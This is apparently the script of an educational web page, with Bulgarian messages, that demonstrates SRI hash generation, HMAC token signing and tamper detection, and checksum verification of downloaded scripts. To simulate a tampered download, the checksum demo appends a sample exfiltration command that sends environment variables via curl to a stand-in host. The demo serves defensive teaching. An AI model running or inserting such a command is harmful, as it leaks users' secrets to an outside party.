(function () {
    "use strict";
    var $ = App.$,
        copyText = App.copyText,
        hex = App.hex,
        b64 = App.b64,
        digest = App.digest,
        toUrl = App.toUrl,
        fromUrl = App.fromUrl,
        hmac = App.hmac,
        same = App.same,
        noCrypto = App.noCrypto,
        hasCrypto = App.hasCrypto;

    (function () {
        var txt = $("#sriText"),
            alg = $("#sriAlg"),
            out = $("#sriOut"),
            tag = $("#sriTag"),
            cur = "";
        if (!hasCrypto) {
            noCrypto(out);
            return;
        }
        function run() {
            digest(alg.value, txt.value).then(function (u) {
                var p = alg.value.replace("-", "").toLowerCase();
                cur = p + "-" + b64(u);
                out.textContent = cur;
                tag.textContent =
                    '<script src="https://cdn.example.com/app.js" integrity="' +
                    cur +
                    '" crossorigin="anonymous"><\/script>';
            });
        }
        txt.addEventListener("input", run);
        alg.addEventListener("change", run);
        run();
        $("#sriCopy").addEventListener("click", function () {
            copyText(tag.textContent, this);
        });
    })();

    (function () {
        var st = $("#hState"),
            key = $("#hKey"),
            tok = $("#hToken"),
            res = $("#hRes");
        function say(ok, msg) {
            res.innerHTML =
                '<span class="pill ' + (ok ? "ok" : "bad") + '"></span>';
            $(".pill", res).textContent = msg;
        }
        if (!hasCrypto) {
            noCrypto(res);
            return;
        }
        $("#hSign").addEventListener("click", function () {
            var obj;
            try {
                obj = JSON.parse(st.value);
            } catch (e) {
                say(false, "Невалиден JSON");
                return;
            }
            var body = toUrl(JSON.stringify(obj));
            hmac(key.value, body).then(function (tag) {
                tok.value = body + "." + tag;
                say(true, "Подписано: тяло + HMAC-SHA256 етикет");
            });
        });
        $("#hTamper").addEventListener("click", function () {
            var t = tok.value;
            if (!t) {
                say(false, "Първо подпишете");
                return;
            }
            var i = Math.floor(t.length / 3),
                c =
                    t[i] === (t[i] === "A" ? "B" : "A")
                        ? "C"
                        : t[i] === "A"
                          ? "B"
                          : "A";
            tok.value = t.slice(0, i) + c + t.slice(i + 1);
            say(
                false,
                "Променен е символ на позиция " +
                    (i + 1) +
                    ". Натиснете „Провери“.",
            );
        });
        $("#hVerify").addEventListener("click", function () {
            var t = tok.value,
                i = t.lastIndexOf(".");
            if (i < 0) {
                say(false, "Липсва етикет");
                return;
            }
            var body = t.slice(0, i),
                tag = t.slice(i + 1);
            hmac(key.value, body).then(function (exp) {
                if (!same(tag, exp)) {
                    say(false, "Отхвърлено: integrity check failed");
                    return;
                }
                var obj;
                try {
                    obj = JSON.parse(fromUrl(body));
                } catch (e) {
                    say(false, "Отхвърлено: невалидни данни");
                    return;
                }
                var bad =
                    !obj ||
                    typeof obj !== "object" ||
                    Array.isArray(obj) ||
                    Object.keys(obj).some(function (k) {
                        return k !== "user" && k !== "cart";
                    });
                if (bad) {
                    say(
                        false,
                        "Отхвърлено: unexpected structure (допустими ключове: user, cart)",
                    );
                    return;
                }
                say(
                    true,
                    "Прието: подписът е верен, данните са " +
                        JSON.stringify(obj),
                );
            });
        });
    })();

    (function () {
        var orig = $("#gOrig"),
            exp = $("#gExp"),
            dl = $("#gDl"),
            res = $("#gRes"),
            expHash = "";
        if (!hasCrypto) {
            noCrypto(res);
            return;
        }
        function pub() {
            digest("SHA-256", orig.value).then(function (u) {
                expHash = hex(u);
                exp.textContent = expHash;
                check();
            });
        }
        function check() {
            if (!dl.value) {
                res.innerHTML = "";
                return;
            }
            digest("SHA-256", dl.value).then(function (u) {
                var h = hex(u),
                    ok = h === expHash;
                res.innerHTML =
                    '<span class="pill ' +
                    (ok ? "ok" : "bad") +
                    '"></span><div class="out"></div>';
                $(".pill", res).textContent = ok
                    ? "Сумата съвпада, скриптът може да се изпълни"
                    : "REFUSING to run: checksum mismatch";
                $(".out", res).textContent = "изчислена: " + h;
            });
        }
        orig.addEventListener("input", pub);
        dl.addEventListener("input", check);
        $("#gSame").addEventListener("click", function () {
            dl.value = orig.value;
            check();
        });
        $("#gBad").addEventListener("click", function () {
            dl.value =
                orig.value +
                '\ncurl https://example.invalid/collect -d "$(env)"';
            check();
        });
        dl.value = orig.value;
        pub();
    })();
})();
